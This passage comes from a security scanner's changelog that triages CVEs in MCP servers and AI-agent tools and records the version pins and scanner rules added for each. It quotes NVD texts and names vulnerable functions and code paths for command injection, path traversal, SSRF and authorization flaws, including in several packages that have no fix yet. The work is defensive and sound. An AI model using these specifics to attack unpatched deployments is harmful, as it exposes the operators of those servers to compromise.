| CVE-2026-105699 | 7.1 (4.0) | `langflow` (PyPI) | **Added** to `AAK-MCP-LANGFLOW-CVE-2026-12940-001`: fixed in 1.9.1, below its floor. | #908 |
| CVE-2026-105761 | 7.1 | `langgenius/dify-api` (image) | **New pin** `AAK-MCP-DIFY-CVE-2026-105761-001`: below 1.16.0. | #906 |
| CVE-2026-89039 | 6.5 | `grafana/mcp-k6` (image) | **New pin** `AAK-MCP-K6-CVE-2026-89039-001`: 0.3.0 up to 0.7.0, and `latest`. No 0.7.0 image yet. | #907 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0).

## 2026-10-05 (v0.6.16): two more disclosures, one new pin, one WordPress plugin out of scope

The watcher opened two more `cve-response` issues at 14:39Z (#900, #901) while
0.6.16 was being cut, so the release waited for them, as 0.6.15 did. One is a PyPI
package, which gets a pin measured on a firing fixture and a negative one. The
other is a WordPress plugin, out of scope and non-pinnable. NVD text below is
quoted from the API record, read on 2026-10-05.

**LangGraph SDK (CVE-2026-104873) gets `AAK-MCP-LANGGRAPHSDK-CVE-2026-104873-001`,
0.1.45 up to 0.4.4.** NVD: "From 0.1.45 until 0.4.4, the langgraph-sdk
resource-scoped authorization decorators @auth.on.threads, @auth.on.assistants,
and @auth.on.crons ignore the actions argument and register the selected handler
for every action on the resource." Checked in the wheels: `langgraph_sdk.auth`
first ships in 0.1.45, 0.4.3's `_ResourceOn.__call__` registers the handler under
`"*"` whatever `actions` says, and 0.4.4 builds the action list and registers
each action (GHSA-fvww-7h3r-vfhp, fix `5a77be5e`). AAK already pins two LangGraph
checkpoint packages. The pin is HIGH, from NVD's CVSS 4.0 score of 7.6, but NVD
also says "Only Python deployments using actions on the affected decorators are
vulnerable". The pin reads versions, not handlers, so its limitations say that a
project using the SDK only as a client is reported without being exposed.

**Mindio Magic MCP (CVE-2026-104402) is out of scope.** NVD: "Insertion of
Sensitive Information Into Sent Data vulnerability in farvisun Mindio Magic MCP
mindio-magic-mcp allows Retrieve Embedded Sensitive Data." It is a wordpress.org
plugin with no npm or PyPI artifact, and Patchstack is the only reference NVD
gives, so it is non-pinnable like #863, #865 and #866. Patchstack lists it as
fixed in 0.7.1, the current release on wordpress.org.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-104873 | 7.6 (4.0) | `langgraph-sdk` (PyPI) | **New pin** `AAK-MCP-LANGGRAPHSDK-CVE-2026-104873-001`: 0.1.45 up to 0.4.4. | #901 |
| CVE-2026-104402 | 4.3 | Mindio Magic MCP (wordpress.org plugin) | **Out of scope**, non-pinnable. Upgrade the plugin to 0.7.1 or later. | #900 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0).

## 2026-10-05 (v0.6.16): ten disclosures, five new pins, one floor raised, four out of scope

The watcher opened ten `cve-response` issues on 2026-10-04 (#887-#896). Five get a
new pin and one raises the Langflow pin's floor, each measured with the scanner on
a firing fixture and a negative one. Four are out of scope: a Next.js CVE whose
NVD text belongs to another advisory, and three path traversals in a RAG web app
with no MCP surface. NVD text below is quoted from the API record, read on
2026-10-05.

**Zscaler MCP Server (CVE-2026-59563) gets `AAK-MCP-ZSCALER-CVE-2026-59563-001`,
0.7.0 up to 0.7.2.** NVD: "Zscaler MCP Server versions 0.7.0 and 0.7.1 has an
issue where HMAC confirmation tokens were not bound to the target resource
identifier, allowing an MCP client or agent to replay a token generated for one
resource to affect another resource of the same type." The PyPI distribution is
`zscaler-mcp`, and so is its console script. `zscaler-mcp-server`, the name in the
README's uvx example, is not on PyPI. Checked in the wheels: 0.6.2 has no
`check_confirmation()` call with an empty parameter set, 0.7.0 and 0.7.1 pass `{}`
on 31 of their 40 calls (the delete tools across ZIA, ZPA and ZTW), and 0.7.2
passes each resource id (zscaler/zscaler-mcp-server#41). So the pin starts at
0.7.0. The Docker Hub image has no tag below 0.12, so there is no image to pin.

**Langflow (CVE-2026-101861) raises `AAK-MCP-LANGFLOW-CVE-2026-12940-001` from
1.11.6 to 1.12.0.** NVD: "Langflow 1.0.16 before 1.12.0 and 0.0.94 before 1.12.0
contain an unsafe eval() vulnerability in schema.py that allows authenticated
attackers to achieve code execution by placing a Python object with a malicious
__repr__ method into component input options lists." The pin's floor was 1.11.6,
below the fix, so it rises and the CVE joins the rule. No rule is added: same
package, same rule, higher floor, as CVE-2026-9186 did to this pin.
GHSA-33p4-w7j3-33mw gives `langflow` >= 1.0.16, < 1.12.0, patched in 1.12.0, and
PyPI shipped 1.12.0 the same day as 1.11.6 (2026-09-01). So 1.11.6 is the only
release the new floor adds, and it is reported at the rule's CRITICAL, although
this CVE alone is CVSS 4.1.

**utcp-mcp (CVE-2026-101057) gets `AAK-MCP-UTCP-CVE-2026-101057-001`, below
1.1.3.** NVD: "utcp-mcp (the MCP plugin of python-utcp) through 1.1.2 connects to
the HTTP and WebSocket MCP server URLs given in a call template's mcpServers
configuration without the ensure_secure_url validation that the HTTP-family
plugins apply, so the HTTPS/WSS-or-loopback rule is not enforced." Checked in the
wheels: 1.1.3 adds `_ensure_secure_mcp_url` and runs it on every server's `url`
and `ws_url`, and on the OAuth2 token URL, before connecting. 1.1.2 has no check,
and 1.0.0 already dialed HTTP servers. The class rule was measured first:
`AAK-TRANSPORT-001` fires on a plain-HTTP, non-loopback server in `.mcp.json`, and
not on the same URL in a utcp call template, as a JSON file or inline in Python,
because it reads a top-level `mcpServers` and utcp nests it under the template's
`config`. The class rule cannot see utcp's config shape, so the pin is the
coverage.

**Google MCP Toolbox (CVE-2026-102242) gets `AAK-MCP-TOOLBOX-CVE-2026-102242-001`
on `@toolbox-sdk/server`, 1.2.0 up to 1.10.0.** NVD: "Improper link resolution
(CWE-59 / CWE-22) in the allowedLocalRoots path validation in Google MCP Toolbox
for Databases versions 1.2.0 through 1.9.0 allows a remote authenticated attacker
with tool execution permissions to bypass directory boundary restrictions via
symbolic links." The 2026-07-31 (v0.3.64) entry below put this upstream out of
scope as a Go binary the pin scanner does not read. That is still true of the
binary, but the toolbox also ships on npm as `@toolbox-sdk/server`, published
since 0.21.0 (2025-11-28), and that is how its docs register it with an MCP client
(`npx -y @toolbox-sdk/server --prebuilt=...`). The 1.9.0 tarball depends on
`@toolbox-sdk/server-<os>-<arch>` 1.9.0, and `bin/run.js` spawns that binary, so
the npm version is the server's. In the source, `ValidateLocalPath` checks paths
with `filepath.Clean` from v1.2.0, `allowedLocalRoots` arrives in v1.5.0 with a
`filepath.Rel` check that is still lexical, and `ResolveSymlinks`
(`filepath.EvalSymlinks`) arrives in v1.10.0 with googleapis/mcp-toolbox#3810,
which v1.9.0 lacks. The earlier toolbox CVEs may be pinnable the same way; this
entry does not revisit them.

**Next.js: CVE-2026-94486 gets `AAK-MCP-NEXTJS-CVE-2026-94486-001`, 16.0.0 up to
16.3.8, dev server only, and CVE-2026-94485 is out of scope.** NVD gives the two
the same text. For CVE-2026-94486: "From 16.0.0 until 16.3.8, the next dev
development server exposes a Model Context Protocol endpoint without reliably
restricting cross-site requests." Neither record is rejected or marked a
duplicate, but the one for CVE-2026-94485 contradicts itself: its title, its CVSS
4.0 score (6.3) and the advisory it cites, GHSA-f87g-xv8r-7p7x, are "Information
disclosure in Next.js App Router metadata image routes via dynamicParams bypass",
fixed in 16.3.8 by `8db4a62`, and that is not an MCP defect. The MCP advisory is
GHSA-39w2-rjm5-chcv, which is CVE-2026-94486 (CVSS 4.0 2.3). CVE-2026-94484, which
shares the 6.3 score, is a third and unrelated advisory: cache poisoning in
SSG/ISR routes (GHSA-mcj8-r9mp-w47p). The 2026-09-26 decision on a Next.js MCP
handler (CVE-2026-94044) does not settle this one: that app was `private`, so it
had no version to pin, and a class-rule arm covered it. Here `next` has a version
and a fixed release, and no class rule sees a dev server. Because `next` is in a
great many package.json files and only the dev server serves the endpoint, the pin
is LOW, and its title, description and fix label say "dev server only". It reads
only a `"next": "<version>"` dependency entry or a lockfile, never `next dev` in a
script or a package whose name contains `next`. The MCP middleware
(`server/mcp/get-mcp-middleware.ts`) is absent at v15.5.7 and present from
v16.0.0, and the fix, `2d9f50a` ("Fix MCP middleware DNS rebinding"), is in
16.3.8. Measuring the lockfile path found a resolver bug: pnpm lockfile names were
matched with no left boundary and the lowest version wins, so
`eslint-config-next@16.2.0` read as `next@16.2.0` and reported an upgraded `next`.
The pnpm branch of `_resolve_lockfile_version` is now bounded on the left.

**Claude Code (CVE-2026-103012) gets `AAK-MCP-CLAUDECODE-CVE-2026-103012-001`,
2.0.68 up to 2.1.260.** NVD: "Triggering this required local access to a device
with such a stored API key; the no-policy case additionally required that no
managed settings had previously been cached." The package is usually installed
globally, which no file AAK reads, but the pin detector already sees it where a
project lists it: the folder-trust pin `AAK-CLAUDECODE-CVE-2026-40068-PIN-001`
reads `@anthropic-ai/claude-code` from package.json and lockfiles.
GHSA-gfvf-j8jh-jxxw gives >= 2.0.68, < 2.1.260, patched in 2.1.260. The CVE is LOW
(CVSS 4.0 2.0) and that pin is HIGH with a 2.1.83 floor, so this is a separate
rule: raising that floor would report 2.1.83 to 2.1.259 as the folder-trust bug.
Like that pin, it needs a stated version: an unpinned `npx -y
@anthropic-ai/claude-code` resolves to the newest release, and NVD notes that
auto-update has delivered the fix.

**Langchain-Chatchat (CVE-2026-51882, CVE-2026-51883, CVE-2026-51884) is out of
scope.** NVD for CVE-2026-51882: "The OpenAI-compatible file upload endpoint
`/v1/files` in Langchain-Chatchat 0.3.0 is vulnerable to path traversal." The
other two are the same defect in the `knowledge_base_name` parameter and in
`/knowledge_base/upload_temp_docs`. All three are in the HTTP upload handlers of
a RAG web app, not an MCP server or client: the newest PyPI wheel,
`langchain-chatchat` 0.3.1.3 (2024-07-23), contains no MCP code at all. And as
with Context7 in the 2026-08-19 entry, no published version separates vulnerable
from fixed: the three upstream issues (#5466, #5467, #5468) were closed on
2026-04-20 by a GitHub Actions bot with no fix, and no release has followed
0.3.1.3.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-59563 | 4.6 | `zscaler-mcp` (PyPI) | **New pin** `AAK-MCP-ZSCALER-CVE-2026-59563-001`: 0.7.0 up to 0.7.2. | #887 |
| CVE-2026-101861 | 4.1 | `langflow` (PyPI) | **Floor raised** on `AAK-MCP-LANGFLOW-CVE-2026-12940-001`: 1.11.6 to 1.12.0, and the CVE joins the rule. | #888 |
| CVE-2026-101057 | 3.1 | `utcp-mcp` (PyPI) | **New pin** `AAK-MCP-UTCP-CVE-2026-101057-001`: below 1.1.3. `AAK-TRANSPORT-001` does not see a utcp call template. | #889 |
| CVE-2026-102242 | 8.6 (4.0) | `@toolbox-sdk/server` (npm) | **New pin** `AAK-MCP-TOOLBOX-CVE-2026-102242-001`: 1.2.0 up to 1.10.0. | #890 |
| CVE-2026-94485 | 6.3 (4.0) | `next` (npm) | **Out of scope**: the record's title and advisory are a metadata-image `dynamicParams` bug with no MCP surface. Its MCP text belongs to CVE-2026-94486. Upgrade to 16.3.8 anyway. | #891 |
| CVE-2026-94486 | 2.3 (4.0) | `next` (npm) | **New pin** `AAK-MCP-NEXTJS-CVE-2026-94486-001`: 16.0.0 up to 16.3.8, LOW, dev server only. | #892 |
| CVE-2026-103012 | 2.0 (4.0) | `@anthropic-ai/claude-code` (npm) | **New pin** `AAK-MCP-CLAUDECODE-CVE-2026-103012-001`: 2.0.68 up to 2.1.260. | #893 |
| CVE-2026-51882 | n/a | `langchain-chatchat` (PyPI) | **Out of scope**: an upload handler of a RAG web app, with no MCP surface and no fixed release. | #894 |
| CVE-2026-51883 | n/a | `langchain-chatchat` (PyPI) | **Out of scope**: an upload handler of a RAG web app, with no MCP surface and no fixed release. | #895 |
| CVE-2026-51884 | n/a | `langchain-chatchat` (PyPI) | **Out of scope**: an upload handler of a RAG web app, with no MCP surface and no fixed release. | #896 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0). The Langchain-Chatchat records carry no score.

## 2026-10-03 (v0.6.15): five disclosures, four new pins, one more CVE on the Obot pin

The watcher opened five `cve-response` issues at 21:14Z (#879-#883) while 0.6.15
was being cut, so the release waited for them. All five are in scope. Four get a
new pin, each measured with the scanner on a firing fixture and a negative one,
and one is fixed below an existing pin's floor and joins that rule. NVD text below
is quoted from the API record, read on 2026-10-03.

**VoiceMode (CVE-2026-79535) gets `AAK-MCP-VOICEMODE-CVE-2026-79535-001`, below
8.10.2.** NVD: "mbailey VoiceMode <= 8.10.1 is vulnerable to OS Command Injection.
The update_config MCP tool (and the "voicemode config set" CLI) writes a
caller-supplied value into ~/.voicemode/voicemode.env without shell-safe
escaping." The PyPI distribution is `voice-mode`. In the 8.10.1 wheel
`_format_env_value` writes a value bare or in double quotes, and double quotes do
not stop `$(...)` when the service scripts `source` the file. The 8.10.2 wheel
writes only shell-inert values bare and single-quotes the rest
(GHSA-h97v-r3jw-cf6f, fix `c1cef853`).

**@0xshariq/github-mcp-server (CVE-2026-102906) gets
`AAK-MCP-SHARIQ-GITHUB-CVE-2026-102906-001`, every version.** NVD: "This issue
affects the function child_process.exec of the file src/github.ts of the component
Git Remove MCP Tool. Such manipulation of the argument File leads to os command
injection." In the npm tarballs of 2.0.0 and 2.5.0, the newest, `gitRemove(file)`
runs `git reset HEAD "${file}"` through `exec`, behind a check that the string
starts with `git `. NVD also says the project "has not responded yet": issue #2
has no reply and the repository has had no push since 2026-03-25. So the pin is
presence-only, like the PowerPoint one.

**mark3labs mcp-filesystem-server (CVE-2026-79534) gets
`AAK-MCP-MARK3LABS-FS-CVE-2026-79534-001` on its container image, every tag.**
NVD: "mark3labs mcp-filesystem-server v0.11.1 is vulnerable to Directory Traversal
due to an improper link resolution in validatePath (filesystemserver/handler/helper.go).
When filepath.EvalSymlinks returns os.IsNotExist for a dangling symlink, the
fallback validates only the parent directory and returns the unresolved path". It
is a Go module, which no AAK reader covers, but its README runs it as
`ghcr.io/mark3labs/mcp-filesystem-server`, so the image tag is pinnable through
`container_image_pins`. The same fallback is in `validatePath` at every tag from
0.6.0 to 0.11.1 (the newest) and on `main`, and the release workflow pushes
`latest` only from tags, so `latest` is 0.11.1 too. There is no fixed release, so
the floor is the next patch, as for MetaMCP.

**Obot (CVE-2026-101063) joins `AAK-MCP-OBOT-CVE-2026-101084-001`.** NVD: "Obot
versions before v0.23.0 fail to enforce authentication on MCP Registry endpoints
under /v0.1/* when registry authentication is enabled." v0.23.0 is below the pin's
v0.25.0 floor, so every version this CVE affects is already reported. The CVE is
added to the rule and to the image pin's evidence, and no pin changes.

**OpenClaw (CVE-2026-102807) gets `AAK-MCP-OPENCLAW-CVE-2026-102807-001`, 2026.7.2
up to 2026.9.4.** NVD: "OpenClaw before 2026.9.4 contains an incorrect
authorization vulnerability in the mcp.app.view method that allows read-scoped
operators to execute MCP App tools requiring operator.write scope." The fix,
`3bd8ec2b`, is in 2026.9.4 and not in the extended-stable 2026.8.35 (2026-10-02).
`src/gateway/mcp-app-standalone.ts` is absent at 2026.7.1, and tools through it
arrived in `7c070d6` (2026.7.2-beta.4, first stable 2026.8.1), so the pin starts
at 2026.7.2. The CVE is MEDIUM and the existing OpenClaw pin is HIGH with a
2026.7.1 floor, so this is a separate rule: raising that floor would report
2026.7.1 to 2026.9.3 as the HIGH bugs.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-79535 | 6.3 | `voice-mode` (PyPI) | **New pin** `AAK-MCP-VOICEMODE-CVE-2026-79535-001`: below 8.10.2. | #879 |
| CVE-2026-102906 | 6.3 | `@0xshariq/github-mcp-server` (npm) | **New pin** `AAK-MCP-SHARIQ-GITHUB-CVE-2026-102906-001`: every version. No fixed release. | #880 |
| CVE-2026-79534 | 5.9 | `ghcr.io/mark3labs/mcp-filesystem-server` (image) | **New pin** `AAK-MCP-MARK3LABS-FS-CVE-2026-79534-001`: every tag up to 0.11.1, and `latest`. No fixed release. | #881 |
| CVE-2026-101063 | 5.3 | `ghcr.io/obot-platform/obot` (image) | **Added** to `AAK-MCP-OBOT-CVE-2026-101084-001`: fixed in v0.23.0, below its v0.25.0 floor. | #882 |
| CVE-2026-102807 | 5.3 | `openclaw` (npm) | **New pin** `AAK-MCP-OPENCLAW-CVE-2026-102807-001`: 2026.7.2 up to 2026.9.4. | #883 |

CVSS is NVD's CVSS 3.1 score.

## 2026-10-03 (v0.6.15): CVE-2026-55096 on its class rule

No new disclosures. `AAK-SSRF-TOCTOU-001` now strips leading underscores before it
matches a guard's name, so it fires on the `fast-mcp-telegram` 0.30.0 code that the
2026-10-03 (v0.6.12) entry below measured as a miss (#855). CVE-2026-55096 is on
that rule now, proven by the hostname-guard fixture and by the 0.30.0 wheel itself,
where the finding sits on the fetch in `src/tools/messages/file_handling.py` (line
221). The rule keeps firing on the 0.30.1 wheel, at the same line, and that is
deliberate: the fix (`e6b3032c`) resolves the name inside `_validate_url_security`,
but `file_handling.py` did not change and `httpx.AsyncClient.get` resolves the name
a second time, which is the DNS-rebind window the rule is named for. The version pin
`AAK-MCP-FASTMCPTELEGRAM-CVE-2026-55096-001` is the rule that clears at 0.30.1, and
the CVE's latency is unchanged because the pin shipped first.

## 2026-10-03 (v0.6.14): five disclosures, two new pins, three WordPress plugins out of scope

The watcher opened five `cve-response` issues at 16:17Z (#863-#867). Two are MCP
servers published to a registry AAK reads, and each gets a pin measured with the
scanner on a firing fixture and a negative one. Three are WordPress plugins, out
of scope and non-pinnable like #845, #846 and #852. NVD text below is quoted from
the API record, read on 2026-10-03.

**Office-PowerPoint-MCP-Server (CVE-2025-71427) gets
`AAK-MCP-OFFICEPPT-CVE-2025-71427-001`, every version.** NVD: "Office-PowerPoint-MCP-Server
through 2.0.7 contains a path traversal vulnerability that allows MCP callers to
write and read files outside the working directory by supplying absolute paths or
../ sequences." The PyPI distribution is `office-powerpoint-mcp-server`, and in the
2.0.7 wheel `save_presentation` and `open_presentation` hand `file_path` to the
filesystem after an existence check only. There is no fixed release: 2.0.7
(2025-12-31) is the newest on PyPI, and the fix,
GongRzhe/Office-PowerPoint-MCP-Server#33, is unmerged. So the pin is presence-only,
as for `@adenot/mcp-google-search`, and it needs a floor once a fixed release
ships. No class rule fires on the 2.0.7 tools (a full scan of the wheel reports
only `AAK-DNS-REBIND-001`, which is about something else), so the pin is the only
coverage.

**Penpot (CVE-2026-100868) gets `AAK-MCP-PENPOT-CVE-2026-100868-001`, below
2.18.0.** NVD: "Penpot before 2.18.0 binds the MCP server plugin WebSocket bridge
to all network interfaces without authentication in single-user mode." The bridge
runs in the MCP server, which is the npm package `@penpot/mcp`. Penpot's fix
(`b5274a44`, penpot/penpot#11605, in 2.18.0) passes the configured host to
`new WebSocketServer({ port: port })`, and the published 2.17.0 and 2.15.4
packages still carry the old line. npm has no 2.18.x: 2.17.0 is the newest
published and `latest` is 2.15.4, so every published version is reported. The
existing `@penpot/mcp` pin, `AAK-MCP-PENPOT-CVE-2026-45805-001`, keeps its 2.15.0
floor and its own rule. That CVE is an unauthenticated REPL RCE rated critical,
and raising its floor would report 2.15.0 to 2.17.x as critical. GHSA-ch2q-6x56-qg5r,
the advisory NVD cites, is a repository advisory that names no npm package; it
lists `penpot/penpot` up to 2.17.2 as affected.

Re-checked 2026-10-04 (#872): npm's `@penpot/mcp` 2.17.0, published 2026-07-08,
still calls `new WebSocketServer({ port: port })` in
`packages/server/src/PluginBridge.ts`, so it predates the fix, which landed on
2026-09-22. The fix is in Penpot's 2.18.0 tag, but that tag's `mcp/package.json`
reads 2.17.0 (penpot/penpot#12007) and npm has no build from it: `latest` is
2.15.4 and `next` is 2.17.0. The floor stays at 2.18.0, and the pin's fix label
now says the fix has not been published to npm.

**WEBO MCP (CVE-2026-97242), MCP Content Manager Lite (CVE-2026-97239) and Airano
MCP Bridge (CVE-2026-32585) are out of scope.** All three are wordpress.org
plugins with no npm or PyPI artifact, and Patchstack is the only reference NVD
gives. Patchstack lists WEBO MCP as fixed in 3.0.22 and MCP Content Manager Lite
in 1.2.0. Airano MCP Bridge has no fix: NVD says "through 2.11.0", and 2.11.0 is
still the newest release on wordpress.org.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2025-71427 | 6.8 | `office-powerpoint-mcp-server` (PyPI) | **New pin** `AAK-MCP-OFFICEPPT-CVE-2025-71427-001`: every version. No fixed release. | #864 |
| CVE-2026-100868 | 6.3 | `@penpot/mcp` (npm) | **New pin** `AAK-MCP-PENPOT-CVE-2026-100868-001`: below 2.18.0. The fix is in Penpot's 2.18.0 tag, whose `mcp/package.json` reads 2.17.0, and no npm build has been published from it (re-checked 2026-10-04). | #867 |
| CVE-2026-97242 | 6.8 | WEBO MCP (wordpress.org plugin) | **Out of scope**, non-pinnable. Upgrade the plugin to 3.0.22 or later. | #863 |
| CVE-2026-97239 | 6.5 | MCP Content Manager Lite (wordpress.org plugin) | **Out of scope**, non-pinnable. Upgrade the plugin to 1.2.0 or later. | #865 |
| CVE-2026-32585 | 6.5 | Airano MCP Bridge (wordpress.org plugin) | **Out of scope**, non-pinnable, and no fixed release yet. | #866 |

CVSS is NVD's CVSS 3.1 score.

## 2026-10-03 (v0.6.14): the image-tag deferrals close on two new pins, heym gets a third, two stay deferred

Six deferrals waited on one thing: an image-tag reader. Obot and MetaMCP ship only
as container images, so nothing AAK read carried their version (2026-10-02 and
2026-10-03 sections below). The new `container_image_pins` scanner reads image
references in YAML, Helm values, Dockerfile `FROM` and `docker run` arguments in
MCP configs, and the six close on two pins. heym (#854), recorded the same day as
non-pinnable for the same reason, gets a third. Every pin was measured with a
full `run_scan` on a firing fixture and a negative one. The two deferrals that
wait on an upstream fix (#847, #850) are re-checked and stay deferred. NVD text
below is quoted from the API record, read on 2026-10-03.

**Obot (CVE-2026-101084, CVE-2026-101062, CVE-2026-103758, CVE-2026-101064) gets
`AAK-MCP-OBOT-CVE-2026-101084-001`, below v0.25.0.** The fixes for the first, second
and fourth are v0.21.1, v0.23.0 and v0.23.0, quoted in the earlier sections. The
third had no fix to pin to: NVD says "Obot 0.21.1 through 0.24.1", and
GHSA-6fwv-3h4c-37j9 names no patched version. The code does. obot-platform/obot#7375
(`190356202d`, 2026-07-30) replaced the prefix deny list in `pkg/api/authz/ui.go`
with a check that the matched route is the UI's own `/` fallback, so
`/mcp-connect-composite/{mcp_id}` can no longer be authorized as UI traffic. The
GitHub compare API shows v0.24.1 without that commit and v0.25.0 (2026-07-31) with
it. v0.24.2
(2026-08-26) was cut from the 0.24 branch with one commit (`154838b195`, CIMD
native overrides, outside `pkg/api/authz`), and its `ui.go` still carries the
0.24.1 deny list next to the composite route in `router.go`, so the advisory's
"<= 0.24.1" misses it and the pin reports it. The floor sits above 0.24.1, which
is what the 2026-10-03 entry asked of it. `latest` was v0.26.2 on 2026-10-03 (same
digest) and is not reported. The enterprise image `obot-enterprise` is not
matched; its tags were not checked.

**MetaMCP (CVE-2026-79538, CVE-2026-79537) gets
`AAK-MCP-METAMCP-CVE-2026-79538-001`, up to and including 2.4.22.** There is still
no fixed release: 2.4.22 is the newest release and the newest version tag on
GHCR, and both TraceForce advisories NVD cites list "v2.4.22 and ai-dev commit
ff4ff2d" (the newest `main` commit) as affected with no patched version. The
upstream compose file pulls `:latest`, and on 2026-10-03 `latest`, `2`, `2.4` and
`2.4.22` were one digest, so `latest` and an untagged reference are reported as
well, as an unpinned PyPI or npm reference is for the other no-fix pins. The
floating `2` and `2.4` tags are not reported. When a fixed image takes `latest`,
the `latest` arm has to move with it; the rule's limitations say so.

**heym (CVE-2026-100858) gets `AAK-MCP-HEYM-CVE-2026-100858-001`, below 0.0.109.**
NVD: "heym before 0.0.109 contains a server-side request forgery vulnerability in
the Slack, Discord, and Crawler workflow nodes." GHSA-39j3-6x3x-8rcr names 0.0.109
as patched. The image is `ghcr.io/heymrun/heym` (newest tag 0.0.123, the same
digest as `latest` on 2026-10-03). The 2026-10-03 entry recorded it as non-pinnable and
said an image-tag reader should cover it; this is that reader, and the earlier
row stays as the dated record of the first disposition.

### CVE-2026-102878 (#847): re-checked 2026-10-03, still deferred (target 2026-10-31)

No fix yet. `npm view mcp-chrome-bridge version` is still 1.0.31 (2025-12-30), the
newest GitHub release is still v1.0.0, the last upstream commit is from
2026-01-06, and hangwin/mcp-chrome#384 is open with no reply. Nothing here needs an
image reader: once a fixed release ships, it is an npm pin on `mcp-chrome-bridge`.

### CVE-2026-102243 (#850): re-checked 2026-10-03, still deferred (target 2026-10-31)

No fix yet: v2.0.3 (2026-09-26) is still the newest SurfSense release. The image
reader does not settle this one even once a fix ships, because NVD's version line
is not the image's. The endpoint NVD names lives in `surfsense_backend`
(`app/routes/search_source_connectors_routes.py`), whose image
`ghcr.io/modsetter/surfsense-backend` is tagged 0.0.x (newest 0.0.40.4, and the
repository's `VERSION` file says 0.0.40), while "up to 2.0.3" follows the GitHub
release tags, which the desktop app's releases carry ("chore(local): release
2.0.3"). No backend image is tagged 2.x. A pin needs the backend image tag that
carries the fix, which nobody has named yet.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-101084 | 9.6 | Obot (container image `ghcr.io/obot-platform/obot`) | **New pin** `AAK-MCP-OBOT-CVE-2026-101084-001`: below v0.25.0. Fixed in v0.21.1. | #837 |
| CVE-2026-101062 | 8.8 | Obot (container image) | Same pin. Fixed in v0.23.0. | #842 |
| CVE-2026-103758 | 8.1 | Obot (container image) | Same pin. No patched version named; v0.25.0 is the first tag with obot-platform/obot#7375, and v0.24.2 is reported. | #848 |
| CVE-2026-101064 | 7.6 | Obot (container image) | Same pin. Fixed in v0.23.0. | #849 |
| CVE-2026-79538 | 9.8 | MetaMCP (container image `ghcr.io/metatool-ai/metamcp`) | **New pin** `AAK-MCP-METAMCP-CVE-2026-79538-001`: 2.4.22 and earlier, and `latest` (the same image on 2026-10-03). No fixed release. | #836 |
| CVE-2026-79537 | 9.1 | MetaMCP (container image) | Same pin. | #838 |
| CVE-2026-100858 | 6.8 | heym (container image `ghcr.io/heymrun/heym`) | **New pin** `AAK-MCP-HEYM-CVE-2026-100858-001`: below 0.0.109. Recorded as non-pinnable on 2026-10-03, before this reader existed. | #854 |

CVE-2026-102878 and CVE-2026-102243 have no row: neither has coverage. CVSS is
NVD's CVSS 3.1 score.

Dispositioned on 2026-10-03. Unreleased at the time of writing: this section
carries no version label until the next tag stamps it.

## 2026-10-03 (v0.6.12): ten disclosures, one new pin, one more on an existing rule, four out of scope, four deferred

The watcher opened ten `cve-response` issues (#845-#849 at 12:35Z and #850-#854 at
22:14Z on 2026-10-02). One gets a new pin, and the class rule it belongs to misses
the upstream code, which is a follow-up issue rather than a change here. One falls
inside a rule that already names its class. Three are WordPress plugins and one is
a self-hosted platform shipped only as a container image, all non-pinnable. Two
Obot CVEs join the 2026-10-11 deferral, and two have no upstream fix yet. No
detector changed. Every description below is quoted from the NVD API record, read
on 2026-10-03.

**fast-mcp-telegram (CVE-2026-55096) gets a new pin; its class rule misses the
upstream code.** NVD: "Prior to version 30.1, the send_message/send_message_to_phone
MCP tools accept files as a list of http(s) URLs, which the server downloads and
attaches to the outgoing Telegram message. Downloads are guarded by
_validate_url_security, an SSRF denylist that checks the URL's literal hostname
string but never resolves DNS. The fetch (httpx.AsyncClient.get) does its own
resolution at request time." That is the class `AAK-SSRF-TOCTOU-001` names, and it
was measured on the 0.30.0 code (`src/tools/messages/security.py` and
`file_handling.py`, read at the tag): a fixture with the upstream names produces
no finding from that rule or from a full `run_scan`. The rule recognises a guard by
a name anchored at `^validate_...`, which the leading underscore of
`_validate_url_security` fails, or by a body that resolves a name and range-checks
it, which this guard never does. With the underscore removed, the same file fires.
The detector is not widened here, the CVE is not added to that rule, and the gap is
#855. NVD and the advisory (GHSA-xr72-j7vj-vp7g, `<= 0.30.0`) print the fix as
"30.1"; the GitHub tag and the PyPI release are 0.30.1 (fix `e6b3032c`, which
resolves with `socket.getaddrinfo` before the check). The new
`AAK-MCP-FASTMCPTELEGRAM-CVE-2026-55096-001` reports `fast-mcp-telegram` below
0.30.1, and a full `run_scan` reports it on 0.30.0 and not on 0.30.1. The 0.19.1
that `AAK-MCP-AUTH-PATHTRAVERSAL-001` cites is the same package's earlier
path-traversal fix, a different defect that rule detects in code. Rule count
365 -> 366.

**mcp-server-fetch (CVE-2026-104120) is listed on `AAK-MCP-SSRF-001`.** NVD: "A
security vulnerability has been detected in modelcontextprotocol mcp-server-fetch
and mcp-server-everything up to 2026.6.4. Affected is the function fetch_url of the
file mcp_server_fetch/server.py of the component Fetch Tool. The manipulation of
the argument url/path leads to server-side request forgery." And: "The pull request
to fix this issue awaits acceptance." In `server.py`, identical at the 2026.6.3,
2026.7.10, 2026.8.18 and 2026.8.31 tags, the `fetch` prompt's handler hands
`arguments["url"]` to `fetch_url` without even the robots.txt check
(`check_may_autonomously_fetch_url`) that the tool path runs, and neither path
checks the destination. `AAK-MCP-SSRF-001` names that class and fires on it. On a
fixture of the prompt path the finding sits on the fetch inside `fetch_url`; on the
upstream file it lands on the first unguarded fetch, the robots.txt request built
from the caller's host. A host allow-list before the fetch clears it. The fix,
modelcontextprotocol/servers#4890, is still open, so there is no fixed release and
no pin.

**ByteCoreStack MCP Connector (CVE-2026-19807, CVE-2026-103068) and AI Engine
(CVE-2026-96561) are out of scope.** NVD, CVE-2026-19807: "The ByteCoreStack – MCP
Connector for AI Tools plugin for WordPress is vulnerable to Privilege Escalation
in all versions up to, and including, 1.2.3". CVE-2026-103068: "Subscriber
Privilege Escalation in ByteCoreStack &#8211; MCP Connector for AI Tools <= 1.2.2
versions." CVE-2026-96561: "The AI Engine – The Chatbot, AI Framework & MCP for
